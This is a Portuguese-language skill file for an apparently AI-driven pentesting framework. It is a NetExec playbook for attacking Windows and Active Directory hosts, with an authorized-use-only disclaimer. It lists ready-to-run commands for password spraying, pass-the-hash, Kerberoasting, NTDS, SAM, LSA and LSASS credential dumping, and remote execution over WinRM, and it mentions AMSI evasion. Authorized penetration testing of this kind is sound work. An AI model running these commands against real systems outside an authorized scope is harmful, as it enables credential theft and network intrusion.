---
name: netexec
description: "NetExec (nxc), o sucessor do CrackMapExec: enumeracao e execucao em SMB/LDAP/WinRM/MSSQL/RDP/FTP/SSH. Dispare ao ver 445/139 (SMB), 389/88/3268 (AD/LDAP/Kerberos/GC), 5985/5986 (WinRM) ou 1433 (MSSQL), ou sempre que tiver uma credencial valida. Valida creds, lista shares, enumera usuarios e politica, faz roasting, coleta BloodHound e dumpa NTDS."
license: Apache-2.0
metadata:
  author: anubis
  category: lateral
---

# Playbook CLI do NetExec (nxc)

> Uso autorizado apenas. Tudo aqui vale somente dentro do escopo e das regras de
> engajamento carregados em ``anubis.guard``. Alvo fora de escopo: pare na hora.

## Quando usar
No instante em que o recon devolver qualquer uma destas pistas, carregue esta skill
e use o `nxc`:
- SMB respondendo (445 ou 139),
- um controlador de dominio ou servico de AD (LDAP 389, LDAPS 636, Kerberos 88,
  Global Catalog 3268/3269),
- WinRM (5985/5986), MSSQL (1433), RDP (3389), FTP (21) ou SSH (22),
- ou no momento em que cair uma credencial valida na sua mao (par usuario/senha ou
  hash NTLM, com ou sem dominio).

Este e o primeiro movimento de identidade em engajamento Windows: confirmar se a
credencial vale, descobrir onde ela e admin, mapear shares legiveis, enumerar usuarios
e a politica de senha, puxar hashes roastaveis e desenhar o proximo salto. Prefira o
`nxc` ao brute force sempre que a questao for validar credencial: ele tenta so o que
voce manda, uma vez, sem a enxurrada de tentativas que trava conta. Para a cadeia
completa de AD (BloodHound a fundo, ADCS/ESC, coercao e relay, DCSync) use junto a
skill `active-directory`.

## Pré-requisitos / escopo
- Engajamento com escopo e autorizacao validos (``anubis.guard.scope``); o host tem
  que estar in-scope antes de qualquer comando. Em AD, lembre que tocar o DC deixa
  rastro em log de seguranca e pode acionar alerta: confirme que isso esta na RoE.
- Rota de rede ate o host, a subnet ou o DC alvo. O sandbox padrao de alvo web
  normalmente nao enxerga a subnet interna; teste a conectividade antes (um `nxc smb
  <alvo>` que nem responde ja indica falta de rota, tunel ou pivot).
- `nxc` presente no sandbox (vem na imagem). Confirme com `nxc --version`. Se for usar
  nome por dominio, aponte o resolvedor pro DC com `--dns-server`.
- Deixe claro de onde vem a credencial: conta local da maquina (`--local-auth`) e conta
  de dominio sao coisas distintas e o `nxc` precisa saber qual e.

## Procedimento
Formato geral: `nxc <protocolo> <alvo> [opcoes]`, com protocolo entre
`smb | ldap | winrm | mssql | rdp | ftp | ssh | wmi | nfs`. O `<alvo>` aceita IP,
hostname, FQDN, arquivo de alvos (`-t alvos.txt`) e range CIDR (ex: `10.0.0.0/24`), o
que faz a mesma linha servir pra um host ou pra subnet inteira.

Enumeracao sem credencial (SMB):
```
nxc smb <alvo>                       # info do host + status de SMB signing (via null)
nxc smb <alvo> -u '' -p ''           # null session
nxc smb <alvo> -u guest -p ''        # guest
nxc smb <alvo> --shares              # shares acessiveis por null/guest, quando permitido
```
O `nxc smb <alvo>` puro ja rende recon: nome, dominio, versao de SO/build e, principalmente,
se o `signing` e obrigatorio. Signing nao obrigatorio e pre-requisito para relay NTLM,
entao registre esse atributo. A null session costuma estar fechada em ambiente moderno;
teste mesmo assim porque quando abre entrega usuarios e politica de graca.

Com credencial (usuario/senha OU hash NTLM):
```
nxc smb <alvo> -u <USER> -p <PASS>                  # valida a credencial (Pwn3d! = admin local)
nxc smb <alvo> -u <USER> -H <NTLM_HASH>             # pass-the-hash
nxc smb <alvo> -u <USER> -p <PASS> --local-auth     # conta LOCAL da maquina, nao do dominio
nxc smb <alvo> -u <USER> -p <PASS> --shares         # shares legiveis/graváveis
nxc smb <alvo> -u <USER> -p <PASS> --users          # usuarios do dominio
nxc smb <alvo> -u <USER> -p <PASS> --groups         # grupos do dominio
nxc smb <alvo> -u <USER> -p <PASS> --pass-pol       # politica de senha (antes de brute/spray)
nxc smb <alvo> -u <USER> -p <PASS> --loggedon-users # quem esta logado (alvo p/ roubo de token)
nxc smb <alvo> -u <USER> -p <PASS> --sessions       # sessoes ativas
nxc smb <alvo> -u <USER> -p <PASS> --rid-brute      # enumera usuarios por RID, util em null/guest parcial
nxc smb <SUBNET> -u <USER> -p <PASS>                # valida/spraya a credencial na subnet inteira
```
No PtH o formato do hash e o NT (32 hex). O `--local-auth` vale ouro: a MESMA senha de
admin local reaproveitada em varias maquinas e um dos caminhos de lateral mais comuns,
e esse flag deixa voce varrer a subnet procurando onde aquele admin local repete.

AD via LDAP (contra o DC):
```
nxc ldap <DC> -u <USER> -p <PASS> --asreproast asrep.txt      # contas sem pre-auth (AS-REP)
nxc ldap <DC> -u <USER> -p <PASS> --kerberoasting kerb.txt    # SPNs roastaveis
nxc ldap <DC> -u <USER> -p <PASS> --trusted-for-delegation    # contas com delegacao
nxc ldap <DC> -u <USER> -p <PASS> --bloodhound --collection-method All --dns-server <DC_IP>
```
O roasting via LDAP so precisa de qualquer usuario de dominio autenticado (no AS-REP,
em muitos casos nem isso). Os arquivos de saida saem no formato que o hashcat consome
direto. O `--bloodhound` coleta o grafo de relacoes; sem o `--dns-server` apontando pro
DC a coleta falha em resolver nomes.

Com admin de dominio ou local:
```
nxc smb <DC> -u <USER> -p <PASS> --ntds             # dump do NTDS.dit (hashes do dominio todo)
nxc smb <alvo> -u <USER> -p <PASS> --sam            # hashes locais (SAM) da maquina
nxc smb <alvo> -u <USER> -p <PASS> --lsa            # segredos LSA (senhas em cache, service accounts)
nxc winrm <alvo> -u <USER> -p <PASS> -x 'whoami /all'   # exec remota via WinRM (cmd)
nxc winrm <alvo> -u <USER> -p <PASS> -X 'Get-Process'   # exec remota via WinRM (PowerShell)
nxc mssql <alvo> -u <USER> -p <PASS>                # acesso MSSQL (ver modulo mssql_priv, xp_cmdshell)
nxc mssql <alvo> -u <USER> -p <PASS> -q 'SELECT @@version'   # query direta
```
O `--ntds` so roda com privilegio de admin de dominio (ou equivalente que leia o
NTDS.dit) e e barulhento: e um dos picos de deteccao do engajamento, dispare so quando
a RoE cobrir e o objetivo justificar. Em WinRM, `-x` roda no cmd e `-X` roda no
PowerShell; use `-X` quando precisar de cmdlet ou de evasao de AMSI planejada.

Modulos (`-M`), muitos uteis:
```
nxc smb <alvo> -u <USER> -p <PASS> -M spider_plus   # varre shares e indexa arquivos (procura senha/config)
nxc smb <alvo> -u '' -p '' -M zerologon             # checa CVE-2020-1472 (so checa, nao explora as cegas)
nxc smb <alvo> -u <USER> -p <PASS> -M lsassy        # extrai credenciais da memoria do LSASS
nxc ldap <DC> -u <USER> -p <PASS> -M maq            # MachineAccountQuota (relevante pra RBCD)
nxc ldap <DC> -u <USER> -p <PASS> -M adcs           # localiza templates de certificado (ADCS/ESC)
nxc --list-modules                                  # lista todos os modulos disponiveis
nxc smb -M spider_plus --options                    # mostra as opcoes de um modulo (-o CHAVE=valor)
```
Cada modulo aceita opcoes via `-o CHAVE=valor`; use `--options` depois do `-M` pra ver
o que cada um expoe. O `spider_plus` costuma ser o atalho mais rapido pra achar senha
em texto claro dentro de share mal configurado.

Regras de uso:
- Rode `--pass-pol` ANTES de qualquer spray, pra conhecer o limiar de lockout e nao
  travar conta.
- Um alvo por vez no spray inicial; `Pwn3d!` indica admin naquele host especifico.
- Spraye devagar e registre tudo; conta travada e ruido, risco de deteccao e dano ao
  cliente, nao progresso.
- Hashes obtidos (`$krb5tgs$`/`$krb5asrep$`) vao pra quebra offline (hashcat modo 13100
  pra Kerberoast, 18200 pra AS-REP). O que sai do `--ntds`/`--sam` entra na base de PtH.
- Reaproveite credencial: antes de brutar, teste a credencial que ja tem contra a subnet
  toda e com `--local-auth`. Credencial valida reutilizada e mais rapida e mais silenciosa
  que qualquer brute.

## Evidência a capturar
- A saida do `nxc` que prova o acesso: a linha com `[+]`, o `Pwn3d!`, a lista de shares,
  os usuarios/politica, ou os hashes do `--ntds`/roasting.
- Host, protocolo, qual credencial foi usada (sem imprimir a senha em claro no relatorio),
  o comando exato e o timestamp; vincule ao finding no `exploration_graph`.
- Para hashes dumpados, registre a origem (NTDS, SAM, LSA) e o tipo, nunca o valor em
  claro no corpo do relatorio.

## Saída esperada
Credenciais validadas e o privilegio de cada uma, onde cada conta e admin local, shares
legiveis e graváveis, usuarios e politica de senha, hashes roastaveis/NTDS/SAM e o
proximo salto de lateral movement. Tudo registrado no grafo para o master encadear o
ataque e para o relatorio final reconstruir a trilha.
